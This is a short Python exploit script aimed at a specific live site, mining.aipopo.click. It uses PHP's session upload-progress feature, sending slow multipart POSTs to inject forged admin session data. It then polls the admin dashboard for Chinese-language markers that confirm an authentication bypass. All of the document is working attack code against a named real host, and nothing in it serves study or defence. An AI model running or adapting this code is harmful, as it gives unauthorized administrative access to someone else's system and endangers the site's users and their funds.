import http.client, ssl, threading, time, uuid, re, socket
HOST='mining.aipopo.click'; IP='134.122.128.29'; CTX=ssl._create_unverified_context()
keys=[
 'x|s:1:"1";admin_id|s:1:"1";admin_logged_in|b:1;is_admin|b:1;username|s:5:"admin";admin_username|s:5:"admin";role|s:5:"admin";junk',
 'x|s:1:"1";admin_id|s:1:"1";junk',
 'x|s:1:"1";admin_logged_in|b:1;junk',
 'x|s:1:"1";admin|a:2:{s:2:"id";i:1;s:8:"username";s:5:"admin";}junk',
 'x|s:1:"1";admin|s:1:"1";logged_in|b:1;auth|b:1;user_id|s:1:"1";uid|s:1:"1";junk',
]
def slow_post(sid,key):
 try:
  c=http.client.HTTPSConnection(IP,443,context=CTX,timeout=20)
  b='----x'+uuid.uuid4().hex
  pre=(f'--{b}\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\n{key}\r\n--{b}\r\nContent-Disposition: form-data; name="file"; filename="a.bin"\r\nContent-Type: application/octet-stream\r\n\r\n').encode()
  post=f'\r\n--{b}--\r\n'.encode(); sz=1024*1024; total=len(pre)+sz+len(post)
  c.putrequest('POST','/admin/login.php',skip_host=True)
  c.putheader('Host',HOST); c.putheader('Cookie','PHPSESSID='+sid); c.putheader('Content-Type','multipart/form-data; boundary='+b); c.putheader('Content-Length',str(total)); c.endheaders()
  c.send(pre)
  chunk=b'Z'*(64*1024)
  for _ in range(16): c.send(chunk); time.sleep(.04)
  c.send(post); r=c.getresponse(); r.read(); c.close()
 except Exception as e: pass
def get(path,sid):
 try:
  c=http.client.HTTPSConnection(IP,443,context=CTX,timeout=8)
  c.request('GET',path,headers={'Host':HOST,'Cookie':'PHPSESSID='+sid})
  r=c.getresponse(); d=r.read().decode(errors='replace'); c.close(); return r.status,r.getheader('location',''),d
 except Exception as e: return -1,'',str(e)
for i,key in enumerate(keys):
 sid='sess'+uuid.uuid4().hex[:14]
 t=threading.Thread(target=slow_post,args=(sid,key),daemon=True); t.start(); time.sleep(.18)
 res=[]
 for _ in range(3):
  res.append(get('/admin/index.php',sid)); time.sleep(.08)
 st,loc,body=res[-1]
 print('TRY',i,'sidlen',len(sid),'status',st,'loc',loc,'dash',('退出' in body or '用户管理' in body or '提现' in body),'len',len(body),flush=True)
 if st==200 and ('退出' in body or '用户管理' in body or '提现' in body):
  print('BYPASS',i,sid,'BODY',body[:300].replace('\n',' '),flush=True); break
 t.join(timeout=1)
